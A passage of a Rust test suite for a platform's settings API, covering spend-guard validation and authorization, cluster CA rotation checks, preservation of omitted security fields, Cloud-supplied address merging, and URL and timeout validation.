    #[test]
    fn a_factor_below_the_floor_is_rejected_too_and_the_whole_range_is_accepted() {
        assert_eq!(
            validate_bulk_activation_guards(&cloud_with_factor(Some(0.5)))
                .expect_err("below the floor every project pauses on its first chunk")
                .status_code,
            StatusCode::BAD_REQUEST
        );

        for usable in [
            None,
            Some(MIN_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR),
            Some(temps_config::DEFAULT_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR),
            Some(MAX_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR),
        ] {
            assert!(
                validate_bulk_activation_guards(&cloud_with_factor(usable)).is_ok(),
                "{usable:?} is inside the tuning range and must be accepted"
            );
        }
    }

    #[test]
    fn widening_the_money_guard_needs_an_instance_admin_but_narrowing_does_not() {
        let previous = BulkActivationGuards::from(&cloud_with_factor(Some(5.0)));
        let wider = BulkActivationGuards::from(&cloud_with_factor(Some(40.0)));
        let narrower = BulkActivationGuards::from(&cloud_with_factor(Some(2.0)));

        // A settings:write holder who is not an instance admin may tighten the
        // guard — an operator watching a bill run away must never have to find
        // an administrator before they can stop it — but not loosen it.
        let ordinary = guard_principal(temps_auth::Role::User);
        assert!(authorize_bulk_activation_guard_change(&ordinary, previous, narrower).is_ok());
        assert!(authorize_bulk_activation_guard_change(&ordinary, previous, previous).is_ok());

        let refused = authorize_bulk_activation_guard_change(&ordinary, previous, wider)
            .expect_err("loosening the money guard is an instance-admin action");
        assert_eq!(refused.status_code, StatusCode::FORBIDDEN);
        let body = format!("{refused:?}");
        assert!(body.contains("required_role"), "{body}");
        assert!(body.contains("requested_anomaly_factor"), "{body}");

        // The bar the operator bulk-activation endpoints already use.
        for role in [temps_auth::Role::Admin, temps_auth::Role::PlatformAdmin] {
            assert!(
                authorize_bulk_activation_guard_change(
                    &guard_principal(role.clone()),
                    previous,
                    wider
                )
                .is_ok(),
                "{role} runs the instance and may widen its own spend guard"
            );
        }
    }

    #[test]
    fn omitting_the_factor_is_not_treated_as_a_change_let_alone_a_widening() {
        // The settings PUT replaces the whole document, so a client built before
        // this field existed sends `None`. `None` and `Some(5.0)` are the same
        // guard, and refusing every such save with a 403 would break every
        // unrelated settings write on the instance.
        let unset = BulkActivationGuards::from(&cloud_with_factor(None));
        let explicit_default = BulkActivationGuards::from(&cloud_with_factor(Some(
            temps_config::DEFAULT_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR,
        )));

        assert_eq!(unset, explicit_default);
        assert!(authorize_bulk_activation_guard_change(
            &guard_principal(temps_auth::Role::User),
            unset,
            explicit_default
        )
        .is_ok());
    }

    #[test]
    fn a_guard_change_is_audited_with_both_sides_and_the_direction() {
        // `SETTINGS_UPDATED` carries no field-level values, so under it alone a
        // widened spend ceiling is indistinguishable from a display-name change.
        let event = CloudTelemetryBulkGuardUpdatedAudit {
            context: AuditContext {
                user_id: 71,
                ip_address: Some("127.0.0.1".to_string()),
                user_agent: "test".to_string(),
            },
            previous_anomaly_factor: 5.0,
            new_anomaly_factor: 40.0,
            previous_rate_limit_spans_per_sec: Some(5_000),
            new_rate_limit_spans_per_sec: None,
            widened_anomaly_factor: true,
        };

        assert_eq!(
            AuditOperation::operation_type(&event),
            "CLOUD_TELEMETRY_BULK_GUARD_UPDATED"
        );
        let serialized = AuditOperation::serialize(&event).expect("must serialize");
        assert!(
            serialized.contains("\"previous_anomaly_factor\":5.0"),
            "{serialized}"
        );
        assert!(
            serialized.contains("\"new_anomaly_factor\":40.0"),
            "{serialized}"
        );
        assert!(
            serialized.contains("\"previous_rate_limit_spans_per_sec\":5000"),
            "{serialized}"
        );
        assert!(
            serialized.contains("\"new_rate_limit_spans_per_sec\":null"),
            "{serialized}"
        );
        assert!(
            serialized.contains("\"widened_anomaly_factor\":true"),
            "{serialized}"
        );
    }

    #[test]
    fn a_throttle_change_alone_is_still_a_recordable_guard_change() {
        // The rate limit is the other half of what governs how fast a paid-for
        // activation spends. A change to it with the factor untouched must not
        // fall through the "did anything change" check.
        let previous = BulkActivationGuards::from(&CloudSettings {
            telemetry_bulk_rate_limit_spans_per_sec: Some(1_000),
            ..Default::default()
        });
        let next = BulkActivationGuards::from(&CloudSettings {
            telemetry_bulk_rate_limit_spans_per_sec: None,
            ..Default::default()
        });

        assert_ne!(previous, next);
        // …and removing a throttle is not a widening of the money guard, so it
        // stays under ordinary settings:write.
        assert!(authorize_bulk_activation_guard_change(
            &guard_principal(temps_auth::Role::User),
            previous,
            next
        )
        .is_ok());
    }

    fn disconnected_authorizer() -> temps_auth::DefaultSensitiveActionAuthorizer {
        temps_auth::DefaultSensitiveActionAuthorizer::new(Arc::new(
            sea_orm::DatabaseConnection::Disconnected,
        ))
    }

    #[tokio::test]
    async fn cluster_ca_rotation_rejects_machine_credentials_even_with_permission() {
        let auth = temps_auth::AuthContext::new_api_key(
            rotation_test_user(true),
            None,
            Some(vec![
                temps_auth::Permission::SettingsWrite,
                temps_auth::Permission::ClusterCaRotate,
            ]),
            "rotation-key".to_string(),
            19,
        );

        let error = require_cluster_ca_rotation_authorization(&disconnected_authorizer(), &auth)
            .await
            .expect_err("API keys must never rotate the cluster CA");
        assert_eq!(error.status_code, StatusCode::FORBIDDEN);
        assert_eq!(
            error.body.get("error_code"),
            Some(&serde_json::json!(
                "CLUSTER_CA_ROTATION_BROWSER_SESSION_REQUIRED"
            ))
        );
    }

    #[tokio::test]
    async fn cluster_ca_rotation_rejects_platform_administrators() {
        let auth = temps_auth::AuthContext::new_persisted_session(
            rotation_test_user(true),
            temps_auth::Role::PlatformAdmin,
            24,
        );

        let error = require_cluster_ca_rotation_authorization(&disconnected_authorizer(), &auth)
            .await
            .expect_err("platform administrators must not rotate the cluster CA");
        assert_eq!(error.status_code, StatusCode::FORBIDDEN);
        assert_eq!(
            error.body.get("error_code"),
            Some(&serde_json::json!("CLUSTER_CA_ROTATION_ADMIN_REQUIRED"))
        );
    }

    #[tokio::test]
    async fn cluster_ca_rotation_lets_an_admin_without_mfa_through() {
        let auth = temps_auth::AuthContext::new_persisted_session(
            rotation_test_user(false),
            temps_auth::Role::Admin,
            23,
        );

        // `require_mfa_for_sensitive_actions` is off: no settings were saved.
        let db = sea_orm::MockDatabase::new(sea_orm::DatabaseBackend::Postgres)
            .append_query_results([Vec::<temps_entities::settings::Model>::new()])
            .into_connection();
        let authorizer = temps_auth::DefaultSensitiveActionAuthorizer::new(Arc::new(db));
        require_cluster_ca_rotation_authorization(&authorizer, &auth)
            .await
            .expect("an admin with no factor to re-verify is not asked to enroll one");
    }

    /// An operator's decision to forbid console updates must survive a save
    /// from a client that has never heard of the field.
    ///
    /// `AppSettings` deserializes with `#[serde(default)]` and the PUT replaces
    /// the whole document, so an omitted `self_update` used to come back as
    /// "enabled" — silently re-arming the server's ability to replace its own
    /// binary. Regression test for that: absence means "leave it alone".
    #[test]
    fn omitting_self_update_preserves_the_stored_value() {
        let current = AppSettings {
            self_update: Some(temps_config::SelfUpdateSettings {
                enabled: false,
                channel: Some("stable".to_string()),
            }),
            ..AppSettings::default()
        };
        // What serde produces for a body that never mentioned the field.
        let mut incoming = AppSettings {
            self_update: None,
            ..AppSettings::default()
        };

        preserve_omitted_security_fields(&mut incoming, &current);

        let effective = incoming.self_update();
        assert!(
            !effective.enabled,
            "an omitted self_update must not re-enable console updates"
        );
        assert_eq!(effective.channel.as_deref(), Some("stable"));
    }

    /// An explicit value still wins — this is a preserve, not a freeze.
    #[test]
    fn an_explicit_self_update_value_overrides_the_stored_one() {
        let current = AppSettings {
            self_update: Some(temps_config::SelfUpdateSettings {
                enabled: false,
                channel: None,
            }),
            ..AppSettings::default()
        };
        let mut incoming = AppSettings {
            self_update: Some(temps_config::SelfUpdateSettings {
                enabled: true,
                channel: Some("beta".to_string()),
            }),
            ..AppSettings::default()
        };

        preserve_omitted_security_fields(&mut incoming, &current);

        let effective = incoming.self_update();
        assert!(effective.enabled);
        assert_eq!(effective.channel.as_deref(), Some("beta"));
    }

    /// A never-configured install reads as the documented default.
    #[test]
    fn absent_self_update_reads_as_enabled_by_default() {
        let settings = AppSettings::default();
        assert!(settings.self_update.is_none());
        assert!(settings.self_update().enabled);
        assert_eq!(settings.self_update().channel, None);
    }

    #[test]
    fn omitted_forwarded_ip_trust_preserves_admin_choice() {
        let current = AppSettings {
            trust_loopback_forwarded_ip: Some(true),
            ..AppSettings::default()
        };
        let mut incoming: AppSettings = serde_json::from_value(serde_json::json!({}))
            .expect("an older settings client omits the new field");

        preserve_omitted_security_fields(&mut incoming, &current);

        assert!(incoming.trust_loopback_forwarded_ip());
    }

    #[test]
    fn explicit_forwarded_ip_trust_false_disables_admin_choice() {
        let current = AppSettings {
            trust_loopback_forwarded_ip: Some(true),
            ..AppSettings::default()
        };
        let mut incoming = AppSettings {
            trust_loopback_forwarded_ip: Some(false),
            ..AppSettings::default()
        };

        preserve_omitted_security_fields(&mut incoming, &current);

        assert!(!incoming.trust_loopback_forwarded_ip());
        assert!(!AppSettingsResponse::from(incoming).trust_loopback_forwarded_ip);
    }

    #[test]
    fn generic_settings_update_cannot_enable_cloud_exports() {
        let current = AppSettings::default();
        let mut incoming = AppSettings::default();
        incoming.cloud.telemetry_enabled = true;
        incoming.cloud.backups_enabled = true;
        incoming.cloud.notifications_enabled = true;
        // ADR-045 §5: console access is exactly as unwritable through this
        // endpoint as the three consent flags above -- it is a
        // resource-specific `PATCH /cloud/features` decision (or the
        // bootstrap default), never a side effect of an unrelated settings
        // save.
        incoming.cloud.console_access_enabled = true;
        incoming.cloud.telemetry_consent_bootstrapped = true;
        incoming.cloud.supplied_external_url = Some("https://temps.example.org".to_string());

        preserve_cloud_settings_not_sent_by_every_client(
            &mut incoming,
            &current,
            CloudFieldsSent::default(),
            false,
        );

        assert!(!incoming.cloud.telemetry_enabled);
        assert!(!incoming.cloud.backups_enabled);
        assert!(!incoming.cloud.notifications_enabled);
        assert!(!incoming.cloud.console_access_enabled);
        assert!(!incoming.cloud.telemetry_consent_bootstrapped);
        assert_eq!(incoming.cloud.supplied_external_url, None);
    }

    #[test]
    fn generic_settings_update_preserves_existing_cloud_export_consent() {
        let mut current = AppSettings::default();
        current.cloud.telemetry_enabled = true;
        current.cloud.backups_enabled = true;
        current.cloud.notifications_enabled = true;
        current.cloud.console_access_enabled = true;
        current.cloud.telemetry_consent_bootstrapped = true;
        current.cloud.supplied_external_url = Some("https://plane.console.example.com".into());
        let mut incoming = AppSettings::default();

        preserve_cloud_settings_not_sent_by_every_client(
            &mut incoming,
            &current,
            CloudFieldsSent::default(),
            false,
        );

        assert!(incoming.cloud.telemetry_enabled);
        assert!(incoming.cloud.backups_enabled);
        assert!(incoming.cloud.notifications_enabled);
        assert!(incoming.cloud.console_access_enabled);
        assert!(incoming.cloud.telemetry_consent_bootstrapped);
        assert_eq!(
            incoming.cloud.supplied_external_url,
            current.cloud.supplied_external_url
        );
    }

    /// A client may save a whole document it read before Temps Cloud last wrote
    /// the address. The marker it read says so: the older address must not
    /// come back, and one it chose must.
    #[test]
    fn a_document_older_than_clouds_address_does_not_put_the_old_one_back() {
        let old = "https://plane.console.example.com";
        let new = "https://plane.console.example.org";
        let chosen = "https://temps.example.net";
        let mut current = AppSettings {
            external_url: Some(new.to_string()),
            ..AppSettings::default()
        };
        current.cloud.supplied_external_url = Some(new.to_string());

        for (read, submitted, saved) in [
            (Some(old), Some(old), Some(new)),
            (None, None, Some(new)),
            (Some(old), None, Some(new)),
            (Some(old), Some(chosen), Some(chosen)),
            // Read after Cloud's write: the operator's word, clearing included.
            (Some(new), Some(chosen), Some(chosen)),
            (Some(new), None, None),
            // A request naming its own address as Cloud's gains nothing.
            (Some(chosen), Some(chosen), Some(new)),
        ] {
            let merged = merge_settings_body(
                serde_json::json!({
                    "external_url": submitted,
                    "cloud": { "supplied_external_url": read },
                }),
                &current,
            );
            assert_eq!(
                merged.external_url.as_deref(),
                saved,
                "{read:?} {submitted:?}"
            );
            assert_eq!(merged.cloud.supplied_external_url.as_deref(), Some(new));
        }
    }

    /// A save that shows neither the marker nor a revision may be from before
    /// Cloud's write: it cannot clear Cloud's address, only replace it.
    #[test]
    fn an_unversioned_save_cannot_clear_the_address_cloud_supplied() {
        let cloud = "https://plane.console.example.com";
        let chosen = "https://temps.example.net";
        let mut current = AppSettings {
            external_url: Some(cloud.to_string()),
            ..AppSettings::default()
        };
        current.cloud.supplied_external_url = Some(cloud.to_string());

        for (body, saved) in [
            (serde_json::json!({ "external_url": null }), Some(cloud)),
            (serde_json::json!({ "external_url": " " }), Some(cloud)),
            (serde_json::json!({}), Some(cloud)),
            (serde_json::json!({ "external_url": chosen }), Some(chosen)),
            // What it read, or that it read the latest: the operator's word.
            (
                serde_json::json!({ "external_url": null, "expected_revision": "r1" }),
                None,
            ),
            (
                serde_json::json!({
                    "external_url": null,
                    "cloud": { "supplied_external_url": cloud },
                }),
                None,
            ),
        ] {
            let merged = merge_settings_body(body.clone(), &current);
            assert_eq!(merged.external_url.as_deref(), saved, "{body}");
            assert_eq!(merged.cloud.supplied_external_url.as_deref(), Some(cloud));
        }

        // An address the operator chose is theirs to clear.
        current.external_url = Some(chosen.to_string());
        let merged = merge_settings_body(serde_json::json!({ "external_url": null }), &current);
        assert_eq!(merged.external_url, None);
    }

    /// The preview domain Temps Cloud supplied: what a request may do to it
    /// depends on which document the request was made from.
    #[test]
    fn a_save_keeps_or_replaces_the_preview_domain_cloud_supplied() {
        let old = "b7t2qd.apps.example.com";
        let cloud = "k3x9mw.apps.example.com";
        let chosen = "apps.example.net";
        let mut current = AppSettings {
            preview_domain: cloud.to_string(),
            ..AppSettings::default()
        };
        current.cloud.supplied_preview_domain = Some(cloud.to_string());

        for (body, saved) in [
            // From before Cloud's write, or possibly so.
            (serde_json::json!({ "preview_domain": "localho.st" }), cloud),
            (serde_json::json!({ "preview_domain": "" }), cloud),
            (serde_json::json!({}), cloud),
            (
                serde_json::json!({
                    "preview_domain": old,
                    "cloud": { "supplied_preview_domain": old },
                }),
                cloud,
            ),
            // The operator's word.
            (serde_json::json!({ "preview_domain": chosen }), chosen),
            (
                serde_json::json!({
                    "preview_domain": "localho.st",
                    "expected_revision": "r1",
                    "cloud": { "supplied_preview_domain": cloud },
                }),
                "localho.st",
            ),
            (
                serde_json::json!({
                    "preview_domain": "localho.st",
                    "cloud": { "supplied_preview_domain": cloud },
                }),
                "localho.st",
            ),
            // A request naming its own domain as Cloud's gains nothing.
            (
                serde_json::json!({
                    "preview_domain": chosen,
                    "cloud": { "supplied_preview_domain": chosen },
                }),
                cloud,
            ),
        ] {
            let merged = merge_settings_body(body.clone(), &current);
            assert_eq!(merged.preview_domain, saved, "{body}");
            assert_eq!(merged.cloud.supplied_preview_domain.as_deref(), Some(cloud));
        }

        // The certificate contact supplied with it goes the same way.
        let contact = "certificates@example.com";
        current.letsencrypt.email = Some(contact.to_string());
        for (body, saved) in [
            (
                serde_json::json!({
                    "preview_domain": "localho.st",
                    "letsencrypt": { "email": null },
                }),
                Some(contact),
            ),
            (
                serde_json::json!({
                    "preview_domain": "localho.st",
                    "letsencrypt": { "email": null },
                    "cloud": { "supplied_preview_domain": null },
                }),
                Some(contact),
            ),
            (
                serde_json::json!({ "letsencrypt": { "email": null } }),
                None,
            ),
            (
                serde_json::json!({
                    "preview_domain": "localho.st",
                    "letsencrypt": { "email": "ops@example.org" },
                }),
                Some("ops@example.org"),
            ),
        ] {
            let merged = merge_settings_body(body.clone(), &current);
            assert_eq!(merged.letsencrypt.email.as_deref(), saved, "{body}");
        }

        // On an instance Cloud never supplied one to, nothing is special.
        let merged = merge_settings_body(
            serde_json::json!({
                "preview_domain": "localho.st",
                "cloud": { "supplied_preview_domain": chosen },
            }),
            &AppSettings {
                preview_domain: chosen.to_string(),
                ..AppSettings::default()
            },
        );
        assert_eq!(merged.cloud.supplied_preview_domain, None);
    }

    /// A settings row whose operator-tuned Cloud fields have all been moved off
    /// their defaults, so that "reset to default" is visible as a failure.
    fn stored_settings_with_tuned_cloud_fields() -> AppSettings {
        let mut current = AppSettings::default();
        // ADR-041: a bigger outbox than the 512 MiB default, and a Cloud that
        // is not the production one.
        current.cloud.backend_url = "https://cloud.staging.example".to_string();
        current.cloud.telemetry_outbox_max_bytes = 1024 * 1024 * 1024;
        // ADR-042: a narrowed spend guard and a throttled backfill.
        current.cloud.telemetry_bulk_anomaly_factor = Some(2.0);
        current.cloud.telemetry_bulk_rate_limit_spans_per_sec = Some(5_000);
        current
    }

    /// Mirror exactly what `update_settings` does with a request body: read key
    /// presence off the raw JSON, deserialize, then merge the stored `cloud`
    /// block in. Testing from the wire format is the point — the bug being
    /// guarded against lives in the gap between "key absent" and "value equals
    /// the default", which no test built from an `AppSettings` value could see.
    fn merge_settings_body(mut body: serde_json::Value, current: &AppSettings) -> AppSettings {
        let revision_checked = take_expected_revision(&mut body)
            .expect("a revision is a string")
            .is_some();
        let sent = CloudFieldsSent::from_settings_body(&body);
        fill_omitted_settings(
            &mut body,
            serde_json::to_value(current).expect("settings serialize"),
        );
        let mut incoming: AppSettings =
            serde_json::from_value(body).expect("settings body should deserialize");
        preserve_cloud_settings_not_sent_by_every_client(
            &mut incoming,
            current,
            sent,
            revision_checked,
        );
        incoming
    }

    /// The CLI edits the account email by sending only the email and the
    /// environment, and a client from before the key could be chosen knows
    /// nothing about it. Neither may change which key is ordered next.
    #[test]
    fn editing_the_letsencrypt_email_keeps_the_chosen_certificate_key() {
        let mut stored = AppSettings::default();
        stored.letsencrypt.key_algorithm = temps_config::CertificateKeyAlgorithm::EcdsaP256;

        let merged = merge_settings_body(
            serde_json::json!({
                "letsencrypt": { "email": "new@example.com", "environment": "production" }
            }),
            &stored,
        );

        assert_eq!(merged.letsencrypt.email.as_deref(), Some("new@example.com"));
        assert_eq!(
            merged.letsencrypt.key_algorithm,
            temps_config::CertificateKeyAlgorithm::EcdsaP256
        );
    }

    /// The console's own save has never carried a `cloud` block, and no client
    /// built before ADR-041/ADR-042 does either. Such a save must leave every
    /// operator-tuned Cloud field exactly as stored, not reset it to the
    /// build-time default.
    #[test]
    fn a_settings_save_that_omits_the_cloud_block_keeps_the_stored_spend_guards() {
        let current = stored_settings_with_tuned_cloud_fields();

        // A realistic unrelated save: some other settings page, no `cloud` key.
        let merged = merge_settings_body(
            serde_json::json!({
                "preview_domain": "apps.example.test",
                "insecure_tls": false,
            }),
            &current,
        );

        // ADR-042 §6.3 — the narrowed money guard survives.
        assert_eq!(merged.cloud.telemetry_bulk_anomaly_factor, Some(2.0));
        assert_eq!(merged.cloud.effective_bulk_anomaly_factor(), 2.0);
        assert_ne!(
            merged.cloud.effective_bulk_anomaly_factor(),
            temps_config::DEFAULT_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR
        );
        // ADR-042 §3 — the throttle survives.
        assert_eq!(
            merged.cloud.telemetry_bulk_rate_limit_spans_per_sec,
            Some(5_000)
        );
        // ADR-041 — the outbox ceiling and the Cloud destination survive.
        assert_eq!(merged.cloud.telemetry_outbox_max_bytes, 1024 * 1024 * 1024);
        assert_eq!(merged.cloud.backend_url, "https://cloud.staging.example");
    }

    /// The same save must also not *look* like a guard change, or an operator
    /// holding only `settings:write` would be refused with a 403 (widening 2x
    /// back to the 5x default is instance-admin only) and the audit log would
    /// record a spend-guard change that nobody made.
    #[test]
    fn a_settings_save_that_omits_the_cloud_block_is_not_a_guard_change() {
        let current = stored_settings_with_tuned_cloud_fields();

        let merged = merge_settings_body(
            serde_json::json!({ "preview_domain": "apps.example.test" }),
            &current,
        );

        assert_eq!(
            BulkActivationGuards::from(&merged.cloud),
            BulkActivationGuards::from(&current.cloud)
        );
    }

    /// Preserving is not freezing: a client that names a field still writes it,
    /// including writing it *back to its default value* — the case a
    /// "value equals the default means absent" heuristic would silently drop.
    #[test]
    fn an_explicitly_sent_cloud_field_still_overrides_the_stored_one() {
        let current = stored_settings_with_tuned_cloud_fields();

        let merged = merge_settings_body(
            serde_json::json!({
                "cloud": {
                    "telemetry_bulk_anomaly_factor": 7.5,
                    "backend_url": "https://app.temps.sh",
                }
            }),
            &current,
        );

        assert_eq!(merged.cloud.telemetry_bulk_anomaly_factor, Some(7.5));
        // Explicitly restoring the default destination is a real write.
        assert_eq!(merged.cloud.backend_url, "https://app.temps.sh");
        // The two keys this body did not name are still preserved.
        assert_eq!(
            merged.cloud.telemetry_bulk_rate_limit_spans_per_sec,
            Some(5_000)
        );
        assert_eq!(merged.cloud.telemetry_outbox_max_bytes, 1024 * 1024 * 1024);
    }

    /// An explicit `null` is a value, not an omission: it is how a client
    /// removes the backfill throttle and returns the anomaly factor to the
    /// documented default.
    #[test]
    fn an_explicit_null_clears_a_cloud_field_instead_of_preserving_it() {
        let current = stored_settings_with_tuned_cloud_fields();

        let merged = merge_settings_body(
            serde_json::json!({
                "cloud": {
                    "telemetry_bulk_rate_limit_spans_per_sec": null,
                    "telemetry_bulk_anomaly_factor": null,
                }
            }),
            &current,
        );

        assert_eq!(merged.cloud.telemetry_bulk_rate_limit_spans_per_sec, None);
        assert_eq!(merged.cloud.telemetry_bulk_anomaly_factor, None);
        assert_eq!(
            merged.cloud.effective_bulk_anomaly_factor(),
            temps_config::DEFAULT_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR
        );
        // Still scoped: the unnamed ADR-041 fields are untouched.
        assert_eq!(merged.cloud.telemetry_outbox_max_bytes, 1024 * 1024 * 1024);
        assert_eq!(merged.cloud.backend_url, "https://cloud.staging.example");
    }

    /// `PUT /settings` replaces the whole document, so an absent
    /// `node_failover_after_secs` must be told apart from an explicit `null`.
    #[test]
    fn node_failover_grace_presence_is_read_off_the_wire() {
        let sent = |body: serde_json::Value| {
            SettingsWritePresence::from_settings_body(&body).node_failover_after_secs_sent()
        };

        assert!(!sent(serde_json::json!({})));
        assert!(!sent(
            serde_json::json!({ "multi_node": { "require_mtls": true } })
        ));
        assert!(!sent(serde_json::json!({ "multi_node": null })));
        assert!(sent(serde_json::json!({
            "multi_node": { "node_failover_after_secs": 600 }
        })));

        // Explicit null = "disable automatic failover": present, with no value.
        let disabled = SettingsWritePresence::from_settings_body(&serde_json::json!({
            "multi_node": { "node_failover_after_secs": null }
        }));
        assert!(disabled.node_failover_after_secs_sent());
        assert_eq!(
            disabled.multi_node.and_then(|m| m.node_failover_after_secs),
            Some(None)
        );

        // A body the typed view cannot read reports nothing as sent; the full
        // `AppSettings` deserialization is what rejects it.
        assert!(!sent(serde_json::json!({ "multi_node": "not-an-object" })));
        assert!(!sent(serde_json::json!({
            "multi_node": { "node_failover_after_secs": "soon" }
        })));
    }

    #[test]
    fn cloud_field_presence_is_read_per_key_from_the_request_body() {
        let nothing = CloudFieldsSent::from_settings_body(&serde_json::json!({}));
        assert_eq!(nothing, CloudFieldsSent::default());

        // A `cloud` block that exists but names no operator-tuned field (what a
        // client that only knows about the consent flags would send).
        let consent_only = CloudFieldsSent::from_settings_body(&serde_json::json!({
            "cloud": { "telemetry_enabled": true }
        }));
        assert_eq!(consent_only, CloudFieldsSent::default());

        let outbox_only = CloudFieldsSent::from_settings_body(&serde_json::json!({
            "cloud": { "telemetry_outbox_max_bytes": 1024 }
        }));
        assert!(outbox_only.telemetry_outbox_max_bytes);
        assert!(!outbox_only.backend_url);
        assert!(!outbox_only.telemetry_bulk_anomaly_factor);
        assert!(!outbox_only.telemetry_bulk_rate_limit_spans_per_sec);
    }

    /// The stored value and the effective value must be the same number.
    ///
    /// The runtime clamps on read, so an out-of-range value could never break
    /// the chat — but it would be echoed back by the API and shown in the form,
    /// telling the operator a limit is in force that isn't. Found by testing
    /// the endpoint rather than trusting the clamp.
    #[test]
    fn ai_chat_turn_timeout_outside_the_supported_range_is_rejected() {
        for bad in [0, 5, 29, 3601, 99_999] {
            let limits = AiChatLimitsSettings {
                turn_timeout_secs: bad,
            };
            assert!(
                validate_ai_chat_limits(&limits).is_err(),
                "{bad}s should be rejected"
            );
        }
    }

    #[test]
    fn ai_chat_turn_timeout_within_range_is_accepted() {
        for ok in [30, 120, 900, 3600] {
            let limits = AiChatLimitsSettings {
                turn_timeout_secs: ok,
            };
            assert!(
                validate_ai_chat_limits(&limits).is_ok(),
                "{ok}s should be accepted"
            );
        }
    }

    #[test]
    fn ai_workspace_file_limits_reject_unsafe_or_inconsistent_values() {
        let oversized = AiWorkspaceFileLimitsSettings {
            max_image_preview_size_mb: 17,
            ..AiWorkspaceFileLimitsSettings::default()
        };
        assert!(validate_ai_workspace_file_limits(&oversized).is_err());

        let oversized_download = AiWorkspaceFileLimitsSettings {
            max_download_size_mb: 33,
            ..AiWorkspaceFileLimitsSettings::default()
        };
        assert!(validate_ai_workspace_file_limits(&oversized_download).is_err());

        let inconsistent = AiWorkspaceFileLimitsSettings {
            max_file_size_mb: 16,
            max_upload_size_mb: 8,
            ..AiWorkspaceFileLimitsSettings::default()
        };
        assert!(validate_ai_workspace_file_limits(&inconsistent).is_err());

        let preview_exceeds_download = AiWorkspaceFileLimitsSettings {
            max_image_preview_size_mb: 8,
            max_download_size_mb: 4,
            ..AiWorkspaceFileLimitsSettings::default()
        };
        assert!(validate_ai_workspace_file_limits(&preview_exceeds_download).is_err());
    }

    #[test]
    fn default_ai_workspace_file_limits_are_accepted() {
        assert!(
            validate_ai_workspace_file_limits(&AiWorkspaceFileLimitsSettings::default()).is_ok()
        );
    }

    #[test]
    fn request_timeouts_ceiling_outside_the_supported_range_is_rejected() {
        for bad in [0, 4, 86_401, 999_999] {
            let timeouts = RequestTimeoutSettings {
                max_request_timeout_seconds: bad,
                ..RequestTimeoutSettings::default()
            };
            assert!(
                validate_request_timeouts(&timeouts).is_err(),
                "ceiling {bad}s should be rejected"
            );
        }
    }

    #[test]
    fn request_timeouts_zero_default_is_accepted_as_no_timeout() {
        // 0 is the platform default and an explicit, valid "no timeout"
        // state for each traffic class — not a validation error. Timeouts
        // must be opt-in, so a zero default must never be rejected.
        let sse_zero = RequestTimeoutSettings {
            default_sse_idle_timeout_seconds: 0,
            ..RequestTimeoutSettings::default()
        };
        assert!(
            validate_request_timeouts(&sse_zero).is_ok(),
            "zero SSE default (no timeout) should be accepted"
        );

        let http_zero = RequestTimeoutSettings {
            default_http_timeout_seconds: 0,
            ..RequestTimeoutSettings::default()
        };
        assert!(
            validate_request_timeouts(&http_zero).is_ok(),
            "zero HTTP default (no timeout) should be accepted"
        );

        let websocket_zero = RequestTimeoutSettings {
            default_websocket_idle_timeout_seconds: 0,
            ..RequestTimeoutSettings::default()
        };
        assert!(
            validate_request_timeouts(&websocket_zero).is_ok(),
            "zero WebSocket default (no timeout) should be accepted"
        );
    }

    #[test]
    fn request_timeouts_nonzero_default_outside_range_is_rejected() {
        let http_too_high = RequestTimeoutSettings {
            default_http_timeout_seconds: 90_000,
            ..RequestTimeoutSettings::default()
        };
        assert!(
            validate_request_timeouts(&http_too_high).is_err(),
            "HTTP default above the max ceiling should be rejected"
        );

        let sse_too_high = RequestTimeoutSettings {
            default_sse_idle_timeout_seconds: 90_000,
            ..RequestTimeoutSettings::default()
        };
        assert!(
            validate_request_timeouts(&sse_too_high).is_err(),
            "SSE default above the max ceiling should be rejected"
        );

        let websocket_too_high = RequestTimeoutSettings {
            default_websocket_idle_timeout_seconds: 90_000,
            ..RequestTimeoutSettings::default()
        };
        assert!(
            validate_request_timeouts(&websocket_too_high).is_err(),
            "WebSocket default above the max ceiling should be rejected"
        );
    }

    #[test]
    fn request_timeouts_defaults_are_accepted() {
        assert!(validate_request_timeouts(&RequestTimeoutSettings::default()).is_ok());
    }

    /// The bounds the form advertises must be the bounds the server enforces,
    /// or the UI silently sends values that 400.
    #[test]
    fn advertised_bounds_match_the_runtime_clamp() {
        let min = AiChatLimitsSettings {
            turn_timeout_secs: AiChatLimitsSettings::MIN_TURN_TIMEOUT_SECS,
        };
        let max = AiChatLimitsSettings {
            turn_timeout_secs: AiChatLimitsSettings::MAX_TURN_TIMEOUT_SECS,
        };
        assert_eq!(
            min.turn_timeout().as_secs(),
            u64::from(AiChatLimitsSettings::MIN_TURN_TIMEOUT_SECS)
        );
        assert_eq!(
            max.turn_timeout().as_secs(),
            u64::from(AiChatLimitsSettings::MAX_TURN_TIMEOUT_SECS)
        );
        assert!(validate_ai_chat_limits(&min).is_ok());
        assert!(validate_ai_chat_limits(&max).is_ok());
    }

    // Regression: a client round-tripping a never-configured external_url
    // sends `Some("")` (the form's empty-string default), which previously
    // fell through straight to the http/https prefix check and rejected
    // every settings save with a 400 on any instance that had never set it.
    #[test]
    fn sanitize_optional_url_treats_blank_as_unset() {
        assert_eq!(
            sanitize_optional_url("External", Some(String::new())).unwrap(),
            None
        );
        assert_eq!(
            sanitize_optional_url("External", Some("   ".to_string())).unwrap(),
            None
        );
        assert_eq!(sanitize_optional_url("External", None).unwrap(), None);
    }

    #[test]
    fn sanitize_optional_url_trims_and_strips_trailing_slash() {
        assert_eq!(
            sanitize_optional_url("External", Some("  https://example.com/  ".to_string()))
                .unwrap(),
            Some("https://example.com".to_string())
        );
    }

    #[test]
    fn sanitize_optional_url_rejects_missing_scheme() {
        let err = sanitize_optional_url("External", Some("example.com".to_string())).unwrap_err();
        let detail = err.body.get("detail").and_then(|v| v.as_str()).unwrap();
        assert!(detail.contains("must start with http:// or https://"));
    }

    #[test]
    fn sanitize_optional_url_rejects_query_or_fragment() {
        assert!(
            sanitize_optional_url("External", Some("https://example.com?a=1".to_string())).is_err()
        );
        assert!(
            sanitize_optional_url("External", Some("https://example.com#frag".to_string()))
                .is_err()
        );
    }

    #[test]
    fn sanitize_registry_mirror_prefix_treats_blank_as_unset() {
        assert_eq!(
            sanitize_registry_mirror_prefix(Some(String::new())).unwrap(),
            None
        );
        assert_eq!(
